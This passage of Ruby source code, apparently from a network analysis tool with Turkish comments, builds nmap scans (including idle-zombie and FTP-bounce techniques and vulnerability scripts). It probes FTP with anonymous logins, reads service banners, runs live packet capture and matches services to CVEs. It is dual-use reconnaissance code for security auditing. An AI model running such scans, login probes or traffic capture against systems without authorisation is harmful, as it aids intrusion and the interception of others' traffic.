          add_network_event('nmap_complete', "Nmap tamamlandı: #{target} - #{results[:open_ports].count { |p| p[:state] == 'open' }} açık port", { scan_id: scan_id })
          broadcast('nmap_complete', { scan_id: scan_id, results: results })
        rescue => e
          finalize_nmap_error(scan_id, results, target, e.message, { error: e.message })
        end
      end

      scan_id
    end

    # Nmap Reference Guide (nmap.org/book/man-port-scanning-techniques.html,
    # man-host-discovery.html) içindeki gerçek tarama teknikleri.
    NMAP_TECHNIQUE_FLAGS = {
      'syn' => '-sS', 'connect' => '-sT', 'udp' => '-sU', 'sctp_init' => '-sY',
      'null' => '-sN', 'fin' => '-sF', 'xmas' => '-sX', 'ack' => '-sA',
      'window' => '-sW', 'maimon' => '-sM', 'sctp_cookie' => '-sZ',
      'protocol' => '-sO', 'ping' => '-sn', 'list' => '-sL'
    }.freeze

    def self.nmap_bool(value)
      value == true || %w[true 1 yes].include?(value.to_s.downcase)
    end

    def self.nmap_safe_value(value, name)
      text = value.to_s.strip
      raise ArgumentError, "#{name}_invalid" if text.empty? || text !~ /\A[A-Za-z0-9._:@,\-]+\z/
      text
    end

    def self.nmap_port_spec(value, name, default)
      text = value.to_s.strip
      text = default.to_s if text.empty?
      return '' if text.empty?
      raise ArgumentError, "#{name}_invalid" unless text =~ /\A[0-9,-]+\z/
      text
    end

    def self.build_nmap_flags(options)
      technique_key = options[:scan_type].to_s.strip.downcase
      special = %w[idle ftp_bounce custom]
      technique_key = 'syn' unless NMAP_TECHNIQUE_FLAGS.key?(technique_key) || special.include?(technique_key)

      flags = []
      case technique_key
      when 'idle'
        flags << "-sI #{nmap_safe_value(options[:zombie], 'zombie')}"
      when 'ftp_bounce'
        flags << "-b #{nmap_safe_value(options[:relay], 'ftp_relay')}"
      when 'custom'
        raw = options[:scanflags].to_s.strip.upcase
        tokens = raw.scan(/URG|ACK|PSH|RST|SYN|FIN/).join
        raise ArgumentError, 'scanflags_invalid' if raw.empty? || tokens != raw
        flags << "--scanflags #{raw}"
      else
        flags << NMAP_TECHNIQUE_FLAGS[technique_key]
      end

      # Nmap izin verir: UDP veya bir SCTP tekniği, bir TCP tekniğiyle birleştirilebilir.
      flags << '-sU' if nmap_bool(options[:combine_udp]) && !flags.include?('-sU')
      flags << '-sY' if nmap_bool(options[:combine_sctp]) && !flags.include?('-sY')

      port_scan = !%w[list ping].include?(technique_key) && !nmap_bool(options[:ping_only])
      flags << '-sV' if port_scan && options[:service_scan] != false
      flags << '-O' if port_scan && options[:os_detect] != false
      flags << '-sC' if options[:script_scan] != false && technique_key != 'list'
      flags << '--script=vuln' if port_scan && options[:security_audit] != false
      # Nmap --traceroute'yu connect (-sT) ve idle (-sI) ile desteklemez.
      traceroute_ok = !%w[connect idle list].include?(technique_key)
      flags << '--traceroute' if nmap_bool(options[:traceroute]) && traceroute_ok

      if options[:host_discovery] == false
        flags << '-Pn'
      else
        tcp_ports = nmap_port_spec(options[:discovery_ports], 'discovery_ports', '80,443')
        udp_ports = nmap_port_spec(options[:discovery_udp_ports], 'discovery_udp_ports', '40125')
        sctp_ports = nmap_port_spec(options[:discovery_sctp_ports], 'discovery_sctp_ports', '80')
        protocols = nmap_port_spec(options[:discovery_protocols], 'discovery_protocols', '1,2,4')
        probes = {
          'syn' => "-PS#{tcp_ports}", 'ack' => "-PA#{tcp_ports}",
          'udp' => "-PU#{udp_ports}", 'sctp' => "-PY#{sctp_ports}",
          'icmp_echo' => '-PE', 'icmp_timestamp' => '-PP', 'icmp_mask' => '-PM',
          'protocol' => "-PO#{protocols}"
        }
        Array(options[:discovery_probes]).map(&:to_s).uniq.each do |probe|
          flags << probes[probe] if probes.key?(probe)
        end
        flags << '-sn' if nmap_bool(options[:ping_only])
        flags << '--disable-arp-ping' if nmap_bool(options[:disable_arp_ping])
      end

      flags << '--reason' if options[:reason] != false
      flags << '--open' if options[:show_closed] != true && port_scan

      if port_scan
        port_text = nmap_port_spec(options[:ports], 'ports', '')
        if port_text.empty?
          flags << '--top-ports 100'
        elsif port_text == '1-65535'
          flags << '-p-'
        else
          flags << "-p #{port_text}"
        end
      end

      timing = options[:timing].to_s
      timing = '4' unless timing =~ /\A[0-5]\z/
      flags << "-T#{timing}"
      flags << "--max-rate #{options[:max_rate].to_i}" if options[:max_rate].to_s =~ /\A\d+\z/ && options[:max_rate].to_i.positive?
      flags << "--max-retries #{options[:max_retries].to_i}" if options[:max_retries].to_s =~ /\A\d+\z/
      flags.join(' ')
    end

    def self.nmap_primary_address(host)
      Array(host[:addresses]).find { |a| a[:type].to_s == 'ipv4' }&.[](:address).to_s
    end

    # Nmap güvenlik denetimi/NSE sonuçlarını rapor havuzuna kaydeder.
    # Rapor üretimi bu kaydı okur; taramayı yeniden çalıştırmaz.
    def self.record_nmap_vuln_evidence(results)
      return unless defined?(NetworkAnalyzer::EvidenceStore)
      return unless results.is_a?(Hash)

      vulns = Array(results[:vulnerabilities])
      summary = results[:audit_summary]
      return if vulns.empty? && !summary.is_a?(Hash)

      payload = {
        target: results[:target],
        status: results[:status],
        scan_id: results[:scan_id],
        vulnerabilities: vulns,
        summary: summary,
        source: (summary.is_a?(Hash) ? summary[:source] : nil) || 'nmap_security_audit'
      }
      STATE_MUTEX.synchronize do
        NetworkAnalyzer::EvidenceStore.record(
          STATE, section: 'vulnerabilities', target: results[:target],
          status: results[:status], source: 'nmap_security_audit', data: payload
        )
      end
    end

    # Gerçek nmap binary yoksa kullanıcıya kurulum bilgisi verilir; sahte sonuç üretilmez.
    def self.nmap_unavailable_message
      'Gerçek nmap binary bulunamadı (PATH üzerinde yok). Sahte tarama sonucu üretilmez. ' \
        'Kurulum — Windows: winget install -e --id Insecure.Nmap · Debian/Ubuntu: sudo apt install nmap · ' \
        'macOS: brew install nmap. Kurulumdan sonra NetAnalyzer sunucusunu yeniden başlatın.'
    end

    def self.finalize_nmap_error(scan_id, results, target, error, detail)
      results[:status] = 'error'
      results[:error] = error.to_s[0, 200]
      results[:detail] = detail
      results[:end_time] = Time.now.to_s
      results[:duration] = begin
        Time.now - Time.parse(results[:start_time])
      rescue
        nil
      end
      STATE_MUTEX.synchronize do
        STATE[:nmap_results][scan_id] = results
        STATE[:active_scans].delete(scan_id)
      end
      add_network_event('nmap_error', "Nmap başarısız: #{target} — #{results[:error]}", { scan_id: scan_id })
      broadcast('nmap_error', { scan_id: scan_id, error: results[:error], detail: detail })
    end

    def self.scan_cancelled?(scan_id)
      STATE_MUTEX.synchronize do
        st = STATE[:active_scans][scan_id]
        !!(st && (st[:cancel] || st[:status] == 'cancelled'))
      end
    end

    def self.cancel_nmap_scan(scan_id)
      STATE_MUTEX.synchronize do
        scan = STATE[:active_scans][scan_id]
        if scan
          scan[:cancel] = true
          scan[:status] = 'cancelled'
        end
        if STATE[:nmap_results][scan_id]
          STATE[:nmap_results][scan_id][:status] = 'cancelled'
        end
      end
      true
    end

    def self.parse_port_range(port_str)
      ports = []
      port_str.split(',').each do |part|
        if part.include?('-')
          start_port, end_port = part.split('-').map(&:to_i)
          ports.concat((start_port..end_port).to_a)
        else
          ports << part.to_i
        end
      end
      ports.uniq.sort
    end

    def self.guess_version(banner)
      return nil unless banner
      # Basit versiyon tespiti
      if banner =~ /(\d+\.\d+(\.\d+)?)/
        $1
      else
        nil
      end
    end

    # TTL yalnızca ipucudur; örnek güven yüzdesi verilmez.
    def self.detect_os(target)
      ttl = nil
      begin
        cmd    = NetworkAnalyzer::Portable.ttl_ping_cmd(target)
        output = `#{cmd}`
        ttl    = output[/ttl[=:](\d+)/i, 1].to_i
      rescue
      end
      name = case ttl
             when 64  then 'Linux/Unix (TTL ipucu)'
             when 128 then 'Windows (TTL ipucu)'
             when 255 then 'Cisco/Network (TTL ipucu)'
             else 'Unknown'
             end
      {
        name: name, method: 'ttl_hint', ttl: ttl, confidence: nil,
        note: 'TTL tahminidir; kesin OS tespiti için nmap -O veya p0f gereklidir.'
      }
    end

    def self.run_nmap_scripts(target, open_ports)
      scripts = {}
      
      open_ports.select { |p| p[:state] == 'open' }.each do |port|
        case port[:port]
        when 21
          scripts[port[:port]] = check_ftp_vulns(target)
        when 22
          scripts[port[:port]] = check_ssh_vulns(target, port[:banner])
        when 80, 443, 8080
          scripts[port[:port]] = check_http_vulns(target, port[:port])
        when 445
          scripts[port[:port]] = check_smb_vulns(target)
        when 3306
          scripts[port[:port]] = check_mysql_vulns(target)
        end
      end
      
      scripts
    end

    # Aşağıdaki kontroller gerçek protokol denemeleridir. Sabit sonuç döndürülmez.
    def self.check_ftp_vulns(target)
      sock = nil
      begin
        sock = Socket.tcp(target, 21, connect_timeout: 2)
        banner  = Timeout.timeout(2) { sock.gets }.to_s.strip
        sock.write("USER anonymous\r\n")
        user_resp = Timeout.timeout(2) { sock.gets }.to_s.strip
        sock.write("PASS anonymous@example.com\r\n")
        pass_resp = Timeout.timeout(2) { sock.gets }.to_s.strip
        sock.write("QUIT\r\n") rescue nil
        allowed = user_resp.start_with?('331') && pass_resp.start_with?('230')
        [{
          name: 'ftp-anon',
          output: allowed ? 'Anonymous girişe izin verildi (331 → 230)' : "Anonymous giriş reddedildi (#{user_resp[0, 3]})",
          risk: allowed ? 'high' : 'info',
          evidence: { banner: safe_text(banner, 200), user: safe_text(user_resp, 200), pass: safe_text(pass_resp, 200) }
        }]
      rescue => e
        [{ name: 'ftp-anon', output: "FTP denemesi başarısız: #{safe_text(e.message, 120)}", risk: 'info' }]
      ensure
        sock&.close rescue nil
      end
    end

    def self.check_ssh_vulns(target, banner)
      text = safe_text(banner.to_s, 200)
      match = text.match(/OpenSSH[_-](\d+)\.(\d+)/)
      if match && (match[1].to_i < 7 || (match[1].to_i == 7 && match[2].to_i < 4))
        [{
          name: 'ssh-old-version', output: "Eski OpenSSH sürümü: #{text}", risk: 'high',
          evidence: { banner: text, basis: 'banner sürümü' }
        }]
      else
        [{
          name: 'ssh-banner', output: text.empty? ? 'SSH banner alınamadı' : "SSH banner: #{text}", risk: 'info',
          evidence: { banner: text }
        }]
      end
    end

    def self.check_http_vulns(target, port)
      scheme = [443, 8443].include?(port.to_i) ? 'https' : 'http'
      begin
        uri  = URI("#{scheme}://#{target}:#{port}/")
        http = Net::HTTP.new(uri.host, uri.port)
        http.use_ssl = (scheme == 'https')
        http.verify_mode = OpenSSL::SSL::VERIFY_NONE if http.use_ssl?
        http.open_timeout = 2
        http.read_timeout = 3
        res   = http.request(Net::HTTP::Get.new(uri.request_uri))
        title = res.body.to_s[/<title[^>]*>(.*?)<\/title>/i, 1].to_s.strip
        [{
          name: 'http-title', output: "HTTP #{res.code} · #{title[0, 120]}", risk: 'info',
          evidence: { status: res.code.to_i, server: safe_text(res['server'].to_s, 120), title: safe_text(title, 120) }
        }]
      rescue => e
        [{ name: 'http-title', output: "HTTP isteği başarısız: #{safe_text(e.message, 120)}", risk: 'info' }]
      end
    end

    def self.check_smb_vulns(target)
      sock = nil
      begin
        sock = Socket.tcp(target, 445, connect_timeout: 2)
        sock.close
        sock = nil
        [{
          name: 'smb-port', output: 'TCP/445 açık; SMB signing durumu doğrulanamadı', risk: 'info',
          evidence: { verified: false, reason: 'SMB protokol istemcisi (enum4linux/smbclient) gerekli' }
        }]
      rescue => e
        [{ name: 'smb-port', output: "Bağlantı başarısız: #{safe_text(e.message, 120)}", risk: 'info' }]
      ensure
        sock&.close rescue nil
      end
    end

    def self.check_mysql_vulns(target)
      sock = nil
      begin
        sock = Socket.tcp(target, 3306, connect_timeout: 2)
        greeting = Timeout.timeout(2) { sock.readpartial(512) }.to_s
        sock.close
        sock = nil
        version = greeting[/(\d+\.\d+\.\d+)/, 1]
        [{
          name: 'mysql-info', output: version ? "MySQL greeting sürümü: #{version}" : 'MySQL greeting okunamadı', risk: 'info',
          evidence: { banner: safe_text(greeting, 200), version: version }
        }]
      rescue => e
        [{ name: 'mysql-info', output: "Bağlantı başarısız: #{safe_text(e.message, 120)}", risk: 'info' }]
      ensure
        sock&.close rescue nil
      end
    end

    # ==========================================
    # PACKET CAPTURE
    # ==========================================
    
    # Gerçek paket yakalama: tshark (Npcap), tcpdump veya Windows pktmon.
    # Sahte paket üretimi tamamen kaldırıldı; araç yoksa açık hata döner.
    # PATH, ortam değişkeni, App Paths ve bilinen kurulum dizinlerini
    # tarayan ortak bulucuyu kullanır. Bulunamazsa nil döner.
    def self.find_tool(name, extra_paths = [])
      if name.to_s.match?(/[\\\/]/)
        info = NetworkAnalyzer::ExecutableFinder.probe_path(name.to_s)
        return info[:available] ? info[:path] : nil
      end
      NetworkAnalyzer::ExecutableFinder.verified_path(name.to_s, extra: extra_paths)
    end

    def self.capture_capabilities
      tshark_paths = [
        File.join(ENV['ProgramFiles'].to_s, 'Wireshark', 'tshark.exe'),
        File.join(ENV['ProgramFiles(x86)'].to_s, 'Wireshark', 'tshark.exe'),
        File.join(ENV['LOCALAPPDATA'].to_s, 'Programs', 'Wireshark', 'tshark.exe')
      ].reject { |p| p.include?('/tshark.exe') && p.start_with?('/tshark.exe') }
      tshark = find_tool('tshark', tshark_paths)
      tcpdump = find_tool('tcpdump', ['/usr/sbin/tcpdump', '/usr/bin/tcpdump', '/opt/homebrew/sbin/tcpdump'])
      pktmon = NetworkAnalyzer::Portable.windows? ? find_tool('pktmon') : nil
      pktmon_ok = pktmon ? pktmon_usable?(pktmon) : false
      available = []
      available << 'tshark' if tshark
      available << 'tcpdump' if tcpdump
      available << 'pktmon' if pktmon_ok
      message = if tshark
                  'Wireshark/tshark bulundu — gerçek paket yakalama hazır (Npcap gerekir).'
                elsif tcpdump
                  'tcpdump bulundu — gerçek paket yakalama hazır (root/capability gerekebilir).'
                elsif pktmon_ok
                  'Windows pktmon hazır — gerçek paket yakalama başlatılabilir.'
                else
                  'Gerçek paket yakalama hazır değil: Wireshark/Npcap (tshark) veya tcpdump kurun; pktmon için yönetici yetkisi gerekir. Sahte paket üretilmez.'
                end
      { tshark: tshark, tcpdump: tcpdump, pktmon: pktmon, pktmon_usable: pktmon_ok,
        available: available, message: message }
    end

    def self.pktmon_usable?(path)
      return false unless path
      _out, err, status = Open3.capture3(path.to_s, 'status')
      status.success? && err.to_s !~ /access denied|erişim engellendi|failed to communicate/i
    rescue
      false
    end

    def self.select_capture_backend
      caps = capture_capabilities
      return { kind: 'tshark', path: caps[:tshark] } if caps[:tshark]
      return { kind: 'tcpdump', path: caps[:tcpdump] } if caps[:tcpdump]
      if caps[:pktmon] && pktmon_usable?(caps[:pktmon])
        return { kind: 'pktmon', path: caps[:pktmon] }
      end
      nil
    end

    def self.tshark_devices(path)
      out, status = Open3.capture2(path.to_s, '-D')
      return [] unless status.success?
      out.to_s.each_line.filter_map do |line|
        if line =~ /^\s*(\d+)\.(\S+)\s*(.*)$/
          { id: $1.to_i, name: $2, description: $3.to_s.strip }
        end
      end
    rescue
      []
    end

    def self.resolve_capture_device(interface, backend)
      return nil if interface.to_s.strip.empty?
      target = interface.to_s.strip
      devices = backend[:kind] == 'tshark' ? tshark_devices(backend[:path]) : []
      return target if devices.empty?

      down = target.downcase
      match = devices.find { |d| d[:name].to_s.downcase == down || d[:description].to_s.downcase == down }
      sys = list_interfaces.find { |i| i[:name].to_s.downcase == down }
      if match.nil? && sys
        desc = sys[:description].to_s.downcase
        match = devices.find { |d| !desc.empty? && d[:description].to_s.downcase.include?(desc) } unless desc.empty?
        mac = sys[:mac].to_s.downcase.delete(':')
        match ||= devices.find { |d| !mac.empty? && d[:name].to_s.downcase.include?(mac) } unless mac.empty?
      end
      match ||= devices.find { |d| d[:description].to_s.downcase.include?(down) || d[:name].to_s.downcase.include?(down) }
      match ? match[:name] : target
    end

    def self.build_capture_command(backend, interface, filter)
      device = resolve_capture_device(interface, backend)
      case backend[:kind]
      when 'tshark'
        cmd = [backend[:path]]
        cmd += ['-i', device] if device
        cmd += ['-l', '-n', '-T', 'fields', '-E', "separator=\t", '-E', 'occurrence=f', '-E', 'quote=n']
        %w[frame.time_epoch ip.src ip.dst ipv6.src ipv6.dst _ws.col.Protocol frame.len
           tcp.srcport tcp.dstport udp.srcport udp.dstport icmp.type _ws.col.Info
           eth.src eth.dst ip.ttl tcp.flags].each { |field| cmd += ['-e', field] }
        cmd += ['-f', filter.to_s.strip] if filter.to_s.strip != ''
        cmd
      when 'tcpdump'
        cmd = [backend[:path], '-l', '-n', '-tt', '-s', '0']
        cmd += ['-i', device] if device
        cmd << filter.to_s.strip if filter.to_s.strip != ''
        cmd
      when 'pktmon'
        [backend[:path], 'start', '--capture', '--log-mode', 'real-time',
         '--pkt-size', '0', '--comp', 'nics', '--type', 'all']
      else
        nil
      end
    end

    def self.parse_tshark_line(line)
      f = line.to_s.strip.split("\t", -1)
      return nil if f.length < 6
      src = f[1].to_s.empty? ? f[3].to_s : f[1].to_s
      dst = f[2].to_s.empty? ? f[4].to_s : f[2].to_s
      return nil if src.empty? || dst.empty?

      flags = {}
      flag_map = { 's' => :syn, 'a' => :ack, 'f' => :fin, 'p' => :psh, 'r' => :rst, 'u' => :urg }
      f[16].to_s.downcase.scan(/[safpru]/).uniq.each { |c| flags[flag_map[c]] = true }

      {
        timestamp: (f[0].to_f rescue Time.now.to_f),
        src_ip: safe_text(src, 64), dst_ip: safe_text(dst, 64),
        protocol: safe_text(f[5].to_s, 16).upcase,
        length: f[6].to_i,
        src_port: f[7].to_s.empty? ? f[9].to_i : f[7].to_i,
        dst_port: f[8].to_s.empty? ? f[10].to_i : f[8].to_i,
        ttl: f[15].to_i,
        flags: flags,
        info: safe_text(f[12].to_s, 300),
        src_mac: safe_text(f[13].to_s, 32), dst_mac: safe_text(f[14].to_s, 32),
        capture: 'tshark'
      }
    rescue
      nil
    end

    def self.parse_tcpdump_line(line)
      text = line.to_s
      ip4 = '(?:\d{1,3}(?:\.\d{1,3}){3})'
      m = text.match(/^\s*(\d+\.\d+)\s+IP\s+(#{ip4})\.(\d+)\s+>\s+(#{ip4})\.(\d+)/o)
      if m
        ts = m[1].to_f
        src = m[2]
        src_port = m[3].to_i
        dst = m[4]
        dst_port = m[5].to_i
      else
        m = text.match(/^\s*(\d+\.\d+)\s+IP6?\s+(\S+)\s+>\s+(\S+)/)
        return nil unless m
        ts = m[1].to_f
        src = m[2].to_s.sub(/:\d+$/, '')
        dst = m[3].to_s.sub(/:\d+$/, '')
        src_port = nil
        dst_port = nil
      end
      proto = if text =~ /ICMP/i then 'ICMP'
              elsif text =~ /\bUDP\b/i then 'UDP'
              elsif text =~ /Flags\s*\[/i then 'TCP'
              else 'IP'
              end
      {
        timestamp: ts,
        src_ip: safe_text(src.to_s, 64), dst_ip: safe_text(dst.to_s, 64),
        protocol: proto,
        length: text[/len\s+(\d+)/i, 1].to_i,
        src_port: src_port.to_i, dst_port: dst_port.to_i,
        info: safe_text(text, 300), capture: 'tcpdump'
      }
    rescue
      nil
    end

    def self.parse_pktmon_line(line)
      text = line.to_s
      ips = text.scan(/\b(?:\d{1,3}\.){3}\d{1,3}\b/)
      return nil if ips.length < 2
      ts_raw = text[/(\d{4}-\d{2}-\d{2}[ T]\d{2}:\d{2}:\d{2}(?:[.,]\d+)?)/, 1]
      ts = ts_raw ? (Time.parse(ts_raw.tr(',', '.')) rescue Time.now).to_f : Time.now.to_f
      proto = if text =~ /ICMP/i then 'ICMP'
              elsif text =~ /UDP/i then 'UDP'
              elsif text =~ /TCP/i then 'TCP'
              elsif text =~ /ARP/i then 'ARP'
              else 'IP'
              end
      {
        timestamp: ts,
        src_ip: ips[0], dst_ip: ips[1],
        protocol: proto,
        length: text[/len[:=\s]+(\d+)/i, 1].to_i,
        src_port: (text[/(?:\.|:)(\d{1,5})\s*(?:>|->)\s*(?:\.|:)(\d{1,5})/, 1] || 0).to_i,
        dst_port: (text[/(?:\.|:)(\d{1,5})\s*(?:>|->)\s*(?:\.|:)(\d{1,5})/, 2] || 0).to_i,
        info: safe_text(text, 300), capture: 'pktmon'
      }
    rescue
      nil
    end

    def self.parse_capture_line(line, backend)
      case backend[:kind]
      when 'tshark'  then parse_tshark_line(line)
      when 'tcpdump' then parse_tcpdump_line(line)
      when 'pktmon'  then parse_pktmon_line(line)
      end
    end

    def self.packet_matches_filter?(pkt, filter)
      return true if filter.to_s.strip.empty?
      f = filter.to_s.downcase
      if (m = f.match(/port\s+(\d+)/))
        return true if pkt[:src_port].to_i == m[1].to_i || pkt[:dst_port].to_i == m[1].to_i
      end
      if (m = f.match(/host\s+(\S+)/))
        return true if [pkt[:src_ip], pkt[:dst_ip]].compact.any? { |v| v.to_s.downcase.include?(m[1]) }
      end
      if %w[tcp udp icmp arp].include?(f.strip)
        return true if pkt[:protocol].to_s.downcase == f.strip
      end
      [pkt[:protocol], pkt[:src_ip], pkt[:dst_ip], pkt[:info], pkt[:src_mac], pkt[:dst_mac]]
        .compact.any? { |v| v.to_s.downcase.include?(f) }
    end

    def self.capture_error(message)
      safe = safe_text(message, 300)
      STATE_MUTEX.synchronize do
        STATE[:capturing] = false
        STATE[:capture_error] = safe
        STATE[:capture_pid] = nil
      end
      finalize_capture_session
      add_network_event('error', "Packet capture error: #{safe}")
      broadcast('capture_error', { error: safe })
      { status: 'error', error: safe }
    end

    def self.start_packet_capture(interface = nil, filter = nil)
      stop_packet_capture if STATE_MUTEX.synchronize { STATE[:capturing] || !STATE[:capture_pid].nil? }

      backend = select_capture_backend
      return capture_error(capture_capabilities[:message]) unless backend

      device = resolve_capture_device(interface, backend)
      cmd = build_capture_command(backend, interface, filter)
      return capture_error('Paket yakalama komutu oluşturulamadı') unless cmd

      started = Time.now.to_f
      STATE_MUTEX.synchronize do
        STATE[:capturing] = true
        STATE[:capture_error] = nil
        STATE[:capture_backend] = backend[:kind]
        STATE[:capture_interface] = device || 'default'
        STATE[:capture_filter] = filter.to_s
        STATE[:capture_started] = started
        # Oturum özeti — durdurulduğunda pcap rapor bölümüne kanıt olarak yazılır.
        STATE[:capture_session] = {
          backend: backend[:kind], interface: device || 'default', filter: filter.to_s,
          started_at: Time.at(started).iso8601, t0: started,
          packets: 0, bytes: 0,
          proto: Hash.new(0), src: Hash.new(0), dst: Hash.new(0)
        }
      end

      begin
        stdin, output, wait_thr = Open3.popen2e(*cmd)
        stdin.close
        pid = wait_thr.pid
        STATE_MUTEX.synchronize { STATE[:capture_pid] = pid }

        thread = Thread.new do
          begin
            output.each_line do |line|
              break unless STATE_MUTEX.synchronize { STATE[:capturing] }
              pkt = parse_capture_line(line, backend)
              next unless pkt
              next unless packet_matches_filter?(pkt, filter)
              process_packet(pkt)
            end
            status = wait_thr.value
            intentional = STATE_MUTEX.synchronize { !STATE[:capturing] }
            unless intentional
              msg = "Capture process exited (#{status.exitstatus || status.signo || 'unknown'}). " \
                    "#{backend[:kind]} gerçek yakalama için gerekli yetki/arayüzü kontrol edin."
              capture_error(msg)
            end
          rescue => e
            capture_error(e.message)
          ensure
            output.close rescue nil
          end
        end
        STATE_MUTEX.synchronize { STATE[:capture_thread] = thread }

        label = "#{backend[:kind]} (#{device || 'default'})"
        add_network_event('capture_started', "Real packet capture started on #{label}")
        broadcast('capture_started', {
          backend: backend[:kind], interface: device || 'default', filter: filter.to_s
        })
        { status: 'started', backend: backend[:kind], interface: device || 'default', filter: filter.to_s }
      rescue => e
        capture_error(e.message)
      end
    end

    def self.stop_packet_capture
      pid, thread, backend = STATE_MUTEX.synchronize do
        values = [STATE[:capture_pid], STATE[:capture_thread], STATE[:capture_backend]]
        STATE[:capturing] = false
        STATE[:capture_pid] = nil
        STATE[:capture_thread] = nil
        values
      end

      if pid
        begin
          Process.kill('TERM', pid)
          sleep 0.2
          Process.kill('KILL', pid)
        rescue
        end
      end
      if backend == 'pktmon' && NetworkAnalyzer::Portable.windows?
        path = capture_capabilities[:pktmon]
        Open3.capture3(path, 'stop') if path
      end
      thread.join(2) rescue nil

      finalize_capture_session
      add_network_event('capture_stopped', 'Packet capture stopped')
      broadcast('capture_stopped', { backend: backend, pid: pid })
      { status: 'stopped' }
    end

    # Canlı yakalama oturumunu tek seferlik kapatır ve gerçek sayaçları
    # pcap rapor bölümüne kanıt olarak yazar. Paket yoksa kayıt üretilmez.
    def self.finalize_capture_session
      session = STATE_MUTEX.synchronize do
        s = STATE[:capture_session]
        STATE[:capture_session] = nil
        s
      end
      record_capture_session(session)
      session
    end

    def self.record_capture_session(session)
      return nil unless session.is_a?(Hash)
      return nil if session[:packets].to_i <= 0
      return nil unless defined?(NetworkAnalyzer::EvidenceStore)

      stopped = Time.now
      duration = (stopped.to_f - session[:t0].to_f).round(2)
      proto   = session[:proto] || {}
      top = lambda do |h|
        h.to_a.sort_by { |_ip, n| -n.to_i }.first(20).map { |ip, n| { ip: ip, packets: n } }
      end
      data = {
        live: true,
        backend: session[:backend],
        interface: session[:interface],
        filter: session[:filter],
        file: {
          name: "canli:#{session[:backend]} @ #{session[:interface]}",
          format: 'live', packets: session[:packets], size: session[:bytes],
          duration_s: duration, linktype_name: 'live',
          first_ts: session[:started_at], last_ts: stopped.iso8601
        },
        stats: {
          tcp: proto['TCP'].to_i, udp: proto['UDP'].to_i, icmp: proto['ICMP'].to_i,
          arp: proto['ARP'].to_i, dns: proto['DNS'].to_i, bytes: session[:bytes]
        },
        protocols: proto.to_a.sort_by { |_k, v| -v.to_i }.to_h,
        top_src: top.call(session[:src] || {}),
        top_dst: top.call(session[:dst] || {})
      }
      STATE_MUTEX.synchronize do
        NetworkAnalyzer::EvidenceStore.record(
          STATE, section: 'pcap', target: session[:interface].to_s, status: 'completed',
          source: "capture/#{session[:backend]}", data: data,
          note: 'Canlı paket yakalama oturumu (gerçek tshark/tcpdump/pktmon akışı).'
        )
      end
    end

    def self.process_packet(pkt)
      STATE_MUTEX.synchronize do
        STATE[:captured_packets] << pkt
        STATE[:captured_packets].shift if STATE[:captured_packets].size > 1000
        STATE[:proto_stats][pkt[:protocol]] ||= 0
        STATE[:proto_stats][pkt[:protocol]] += 1

        sess = STATE[:capture_session]
        if sess
          sess[:packets] += 1
          sess[:bytes] += pkt[:length].to_i
          sess[:proto][pkt[:protocol].to_s] += 1
          sess[:src][pkt[:src_ip].to_s] += 1 if pkt[:src_ip]
          sess[:dst][pkt[:dst_ip].to_s] += 1 if pkt[:dst_ip]
        end

        [pkt[:src_ip], pkt[:dst_ip]].each do |ip|
          next unless ip
          STATE[:device_usage][ip] ||= { in: 0, out: 0, packets: 0, last_seen: nil }
          if ip == pkt[:src_ip]
            STATE[:device_usage][ip][:out] += pkt[:length]
          else
            STATE[:device_usage][ip][:in] += pkt[:length]
          end
          STATE[:device_usage][ip][:packets] += 1
          STATE[:device_usage][ip][:last_seen] = Time.now.to_s
        end
        STATE[:packets_total] += 1
      end
      broadcast('packet_captured', pkt)
    end

    # ==========================================
    # METASPLOIT-STYLE MODULES
    # ==========================================
    
    def self.scan_vulnerabilities(target_ip, ports = nil, task_id = nil)
      cancel = lambda { task_id ? scan_cancelled?(task_id) : false }

      on_progress = lambda do |p|
        next unless task_id
        STATE_MUTEX.synchronize do
          st = STATE[:active_scans][task_id]
          if st
            st[:stage] = p[:stage]
            st[:progress] = p[:progress]
          end
          STATE[:vuln_results][task_id] ||= { target: target_ip, status: 'running' }
          STATE[:vuln_results][task_id][:stage] = p[:stage]
          STATE[:vuln_results][task_id][:progress] = p[:progress]
        end
        broadcast('vuln_progress', p)
      end

      on_finding = lambda do |f|
        next unless task_id
        broadcast('vuln_finding', { task_id: task_id, target: target_ip, finding: f[:finding] })
      end

      results = NetworkAnalyzer::VulnScanner.scan(
        target_ip,
        ports: ports,
        task_id: task_id,
        cancelled: cancel,
        on_progress: on_progress,
        on_finding: on_finding
      )

      # CVE korelasyonu: servis banner'ları potansiyel CPE'ye çevrilir, gerçek
      # NVD deposu (SQLite/JSON) varsa sürüm aralığı eşleşmeleri eklenir.
      # Tüm pasif eşleşmeler confidence: 'potential' taşır.
      cve_matches = []
      cpe_candidates = []
      cve_engine = defined?(NetworkAnalyzer::CveEngine) ? NetworkAnalyzer::CveEngine : nil
      cve_status = cve_engine ? cve_engine.status : nil
      cve_available = cve_status ? cve_status[:available] == true : false
      (results[:services] || []).each do |svc|
        next unless cve_engine
        svc_result = cve_engine.match_service(svc)
        if svc_result[:cpe]
          cpe_candidates << svc_result[:cpe].merge(port: svc[:port], service: svc[:service])
        end
        next unless cve_available
        svc_result[:matches].each do |c|
          next unless c[:cve_id]
          entry = {
            port: svc[:port], service: svc[:service], cve_id: c[:cve_id],
            cvss_score: c[:cvss_score], cvss_vector: c[:cvss_vector], severity: c[:severity],
            title: "CVE eşleşmesi: #{c[:cve_id]} (#{svc[:service]} #{svc[:version]})",
            evidence: c[:evidence], description: c[:description],
            cpe: c[:cpe], verification: 'version_range_only', confidence: 'potential', verified: false,
            note: 'Sürüm aralığı eşleşmesi (potansiyel); yamalı olabilir. Aktif doğrulama gerektirir.'
          }
          cve_matches << entry
          results[:vulnerabilities] << entry
          results[:findings] << entry
        end
      end
      results[:cpe_candidates] = cpe_candidates
      verifications_snapshot = STATE_MUTEX.synchronize { Array(STATE[:vuln_verifications]).dup }
      confirmed_findings = if defined?(NetworkAnalyzer::MonitorScore)
                             NetworkAnalyzer::MonitorScore.confirmed_findings_for(target_ip, verifications_snapshot)
                           else
                             []
                           end
      if defined?(NetworkAnalyzer::MonitorScore)
        base_vulnerabilities = Array(results[:vulnerabilities])
        merged_vulnerabilities = NetworkAnalyzer::MonitorScore.merge_confirmed_findings(
          base_vulnerabilities, confirmed_findings
        )
        added_count = [merged_vulnerabilities.length - base_vulnerabilities.length, 0].max
        results[:vulnerabilities] = merged_vulnerabilities
        results[:findings] = merged_vulnerabilities
        results[:confirmed_finding_count] = confirmed_findings.length
        results[:confirmed_added_count] = added_count
